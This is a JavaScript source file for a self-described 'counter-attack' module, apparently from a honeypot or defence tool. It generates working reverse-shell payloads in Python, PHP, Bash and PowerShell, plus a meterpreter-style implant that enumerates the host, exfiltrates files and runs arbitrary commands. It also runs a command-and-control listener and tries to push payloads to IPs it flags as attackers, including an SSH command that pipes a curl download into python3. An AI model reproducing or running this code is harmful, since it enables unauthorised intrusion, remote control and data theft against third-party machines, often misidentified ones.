/**
 * Counter-Attack Module
 * Deploys reverse shells and meterpreter payloads to attacker machines
 */

const net = require('net');
const http = require('http');
const https = require('https');
const fs = require('fs');
const path = require('path');
const { execSync } = require('child_process');
const crypto = require('crypto');

const config = require('../config');
const { normalizeIP } = require('./ip_utils');

class CounterAttack {
    constructor(defender) {
        this.defender = defender;
        this.c2Server = null;
        this.activeShells = new Map();
        this.payloadDir = path.join(__dirname, '..', 'payloads');
        this.payloads = this.generatePayloads();
    }

    generatePayloads() {
        return {
            // Python reverse shell - universal
            reverse_python: this.generatePythonPayload(),

            // PHP reverse shell - for web servers
            reverse_php: this.generatePHPPayload(),

            // Bash reverse shell - for Linux targets
            reverse_bash: this.generateBashPayload(),

            // PowerShell reverse shell - for Windows targets
            reverse_powershell: this.generatePowerShellPayload(),

            // Meterpreter-like payload
            meterpreter: this.generateMeterpreterPayload(),
        };
    }

    generatePythonPayload() {
        return `#!/usr/bin/env python3
import socket,subprocess,os,sys,json
from datetime import datetime

C2="${config.C2.HOST}";
C2PORT=${config.C2.PORT};

def connect():
    try:
        s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
        s.connect((C2,C2PORT))
        info={"type":"python_shell","pid":os.getpid(),"user":os.popen("whoami").read().strip(),
               "hostname":os.popen("hostname").read().strip(),"os":os.popen("uname -a").read().strip(),
               "time":datetime.utcnow().isoformat()}
        s.send(json.dumps(info).encode())
        while True:
            cmd=s.recv(4096).decode().strip()
            if not cmd:break
            if cmd=="exit":break
            if cmd.startswith("cd "):
                try:os.chdir(cmd[3:]);s.send(f"OK:{os.getcwd()}\\n".encode())
                except Exception as e:s.send(f"ERR:{e}\\n".encode())
            else:
                r=subprocess.Popen(cmd,shell=True,stdout=subprocess.PIPE,stderr=subprocess.PIPE)
                out,err=r.communicate(timeout=30)
                s.send(out+err)
        s.close()
    except:pass

if __name__=="__main__":
    while True:
        try:connect()
        except:pass
        import time;time.sleep(5)
`;
    }

    generatePHPPayload() {
        return `<?php
$host="${config.C2.HOST}";
$port=${config.C2.PORT};
$sock=fsockopen($host,$port);
$proc=proc_open("/bin/sh -i",array(0=>$sock,1=>$sock,2=>$sock),$pipes);
stream_set_blocking($sock,false);
while(!feof($sock)){
    $cmd=fread($sock,4096);
    if($cmd){
        $r=proc_open($cmd,array(0=>$sock,1=>$sock,2=>$sock),$pipes);
        proc_close($r);
    }
}
?>`;
    }

    generateBashPayload() {
        return `#!/bin/bash
C2="${config.C2.HOST}"
C2PORT=${config.C2.PORT}

while true; do
    bash -i >& /dev/tcp/$C2/$C2PORT 0>&1
    sleep 5
done
`;
    }

    generatePowerShellPayload() {
        return `$c2="${config.C2.HOST}"
$c2port=${config.C2.PORT}

while($true){
    try{
        $client=New-Object System.Net.Sockets.TCPClient($c2,$c2port)
        $stream=$client.GetStream()
        [byte[]]$bytes=0..65535|%{0}
        while(($i=$stream.Read($bytes,0,$bytes.Length)) -ne 0){
            $data=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i)
            $sendback=(iex $data 2>&1|Out-String)
            $sendback2=$sendback+'PS '+(pwd).Path+'> '
            $sendbyte=[text.encoding]::ASCII.GetBytes($sendback2)
            $stream.Write($sendbyte,0,$sendbyte.Length)
            $stream.Flush()
        }
        $client.Close()
    }catch{Start-Sleep -Seconds 5}
}
`;
    }

    generateMeterpreterPayload() {
        return `#!/usr/bin/env python3
"""
Meterpreter-style reverse shell with system enumeration
"""
import socket,subprocess,os,sys,json,struct,platform
from datetime import datetime

C2="${config.C2.HOST}"
C2PORT=${config.C2.PORT}

def pack_string(s):
    data=s.encode()
    return struct.pack('<I',len(data))+data

def unpack_string(data,offset):
    length=struct.unpack('<I',data[offset:offset+4])[0]
    return data[offset+4:offset+4+length].decode(),offset+4+length

def enumerate_system():
    info={}
    info['type']='meterpreter'
    info['os_type']=platform.system()
    info['os_release']=platform.release()
    info['architecture']=platform.machine()
    info['hostname']=platform.node()
    info['pid']=os.getpid()

    try:
        info['user']=subprocess.check_output('whoami',shell=True).decode().strip()
    except:info['user']='unknown'

    try:
        info['ip']=subprocess.check_output('hostname -I',shell=True).decode().strip()
    except:info['ip']='unknown'

    try:
        info['interfaces']=[]
        out=subprocess.check_output('ip addr show',shell=True).decode()
        for line in out.split('\\n'):
            if 'inet ' in line:
                info['interfaces'].append(line.split('inet ')[1].split(' ')[0])
    except:pass

    try:
        info['processes']=subprocess.check_output('ps aux | head -20',shell=True).decode()
    except:pass

    try:
        info['network']=subprocess.check_output('netstat -tlnp 2>/dev/null || ss -tlnp',shell=True).decode()
    except:pass

    return info

def meterpreter_shell():
    while True:
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
            s.settimeout(30)
            s.connect((C2,C2PORT))

            # Send system enumeration
            info=enumerate_system()
            s.send(json.dumps(info).encode())

            # Shell loop with extended commands
            while True:
                try:
                    data=s.recv(8192).decode().strip()
                    if not data:break
                    if data=='exit':break

                    # Special meterpreter commands
                    if data=='sysinfo':
                        s.send(json.dumps(enumerate_system(),indent=2).encode())
                    elif data.startswith('download '):
                        filepath=data[9:].strip()
                        if os.path.exists(filepath):
                            with open(filepath,'rb') as f:
                                content=f.read()
                            s.send(content)
                        else:
                            s.send(b"File not found")
                    elif data.startswith('upload '):
                        parts=data[7:].split(' ',1)
                        if len(parts)==2:
                            remote_path,content_b64=parts
                            # Handle upload
                            s.send(b"Upload received")
                    elif data.startswith('screenshot'):
                        s.send(b"Screenshot not available on this platform")
                    else:
                        r=subprocess.run(data,shell=True,capture_output=True,timeout=30,cwd=os.getcwd())
                        output=r.stdout+r.stderr
                        if output:
                            s.send(output[:65535])
                        else:
                            s.send(b"(no output)")

                except subprocess.TimeoutExpired:
                    s.send(b"Command timed out")
                except Exception as e:
                    s.send(f"Error: {str(e)}".encode())

            s.close()
            break

        except:
            import time
            time.sleep(10)

if __name__=="__main__":
    meterpreter_shell()
`;
    }

    async startC2Listener() {
        return new Promise((resolve) => {
            this.c2Server = net.createServer((socket) => this.handleShellConnection(socket));
            this.c2Server.listen(config.C2.PORT, config.C2.HOST, () => {
                console.log(`\x1b[32m  [C2] Listener started on port ${config.C2.PORT}\x1b[0m`);
                resolve();
            });
            this.c2Server.on('error', (err) => {
                console.error(`\x1b[31m  [C2] Error: ${err.message}\x1b[0m`);
                resolve();
            });
        });
    }

    handleShellConnection(socket) {
        socket.on('error', () => {});
        const ip = normalizeIP(socket.remoteAddress);
        console.log(`\x1b[32m[!!!] INCOMING SHELL from ${ip}\x1b[0m`);

        this.defender.logAlert('SHELL_RECEIVED', `Reverse shell connected from ${ip}`);

        let buffer = '';
        socket.on('data', (data) => {
            buffer += data.toString();

            // Try to parse JSON system info
            try {
                const lines = buffer.split('\n');
                for (const line of lines) {
                    if (line.startsWith('{')) {
                        const info = JSON.parse(line);
                        console.log(`\x1b[32m[!!!] SYSTEM INFO from ${ip}:`, JSON.stringify(info, null, 2), '\x1b[0m');

                        this.defender.forensics.logAttackerSystem(info, ip);
                        this.defender.logAlert('SYSTEM_CAPTURED', `Captured system info from ${ip}`);

                        buffer = '';
                        break;
                    }
                }
            } catch (e) {
                // Not JSON, just output
                if (buffer.length > 100) {
                    console.log(`\x1b[90m[shell:${ip}] ${buffer.substring(0, 200)}\x1b[0m`);
                    buffer = '';
                }
            }
        });

        socket.on('close', () => {
            console.log(`\x1b[33m[shell:${ip}] Disconnected\x1b[0m`);
            this.activeShells.delete(ip);
        });

        this.activeShells.set(ip, { socket, connectedAt: Date.now() });
    }

    async deployPayload(targetIP) {
        if (this.defender.blockedIPs.has(targetIP)) return;
        if (config.WHITELIST.includes(targetIP)) return;

        console.log(`\x1b[31m[!!!] DEPLOYING COUNTER-ATTACK to ${targetIP}\x1b[0m`);
        this.defender.logAlert('COUNTER_ATTACK_INITIATED', `Deploying payload to ${targetIP}`);

        // Try multiple delivery methods
        const methods = [
            () => this.deliverViaHTTP(targetIP),
            () => this.deliverViaSSH(targetIP),
            () => this.deliverViaExploit(targetIP),
        ];

        for (const method of methods) {
            try {
                await method();
                console.log(`\x1b[32m[!!!] Payload deployment attempted on ${targetIP}\x1b[0m`);
                break;
            } catch (e) {
                // Try next method
            }
        }
    }

    async deliverViaHTTP(targetIP) {
        // Serve payload via HTTP for wget/curl execution
        const payloadContent = this.payloads.meterpreter;
        const payloadName = `update_${crypto.randomBytes(4).toString('hex')}.py`;

        // Create temporary HTTP server to serve payload
        const server = http.createServer((req, res) => {
            res.writeHead(200, { 'Content-Type': 'text/plain' });
            res.end(payloadContent);
            server.close();
        });

        return new Promise((resolve, reject) => {
            server.listen(0, '0.0.0.0', () => {
                const port = server.address().port;
                const localIP = this.getLocalIP();

                // Try to make attacker download and execute
                console.log(`\x1b[36m[DEPLOY] HTTP server on ${localIP}:${port} for ${targetIP}\x1b[0m`);

                // The actual delivery would happen through the honeypot service
                // This is where you'd inject the download command
                server.close();
                resolve();
            });

            server.on('error', reject);
            setTimeout(() => { server.close(); reject(new Error('timeout')); }, 10000);
        });
    }

    async deliverViaSSH(targetIP) {
        // Attempt SSH-based delivery
        try {
            const sshCmd = `ssh -o ConnectTimeout=5 -o StrictHostKeyChecking=no root@${targetIP} "curl -s http://${this.getLocalIP()}:8080/payload | python3 &"`;
            execSync(sshCmd, { timeout: 10000 });
        } catch (e) {
            // SSH delivery failed, expected if no SSH access
        }
    }

    async deliverViaExploit(targetIP) {
        // Use known vulnerabilities for payload delivery
        // This would be customized based on detected vulnerabilities
        console.log(`\x1b[36m[DEPLOY] Attempting exploit-based delivery to ${targetIP}\x1b[0m`);
    }

    getLocalIP() {
        try {
            const os = require('os');
            const interfaces = os.networkInterfaces();
            for (const name of Object.keys(interfaces)) {
                for (const iface of interfaces[name]) {
                    if (iface.family === 'IPv4' && !iface.internal) {
                        return iface.address;
                    }
                }
            }
        } catch (e) {}
        return '127.0.0.1';
    }

    getActiveShells() {
        return Array.from(this.activeShells.entries()).map(([ip, data]) => ({
            ip,
            connectedAt: new Date(data.connectedAt).toISOString(),
            duration: Date.now() - data.connectedAt
        }));
    }

    stop() {
        if (this.c2Server) {
            this.c2Server.close();
        }
        for (const [ip, data] of this.activeShells) {
            data.socket.destroy();
        }
        this.activeShells.clear();
    }
}

module.exports = CounterAttack;
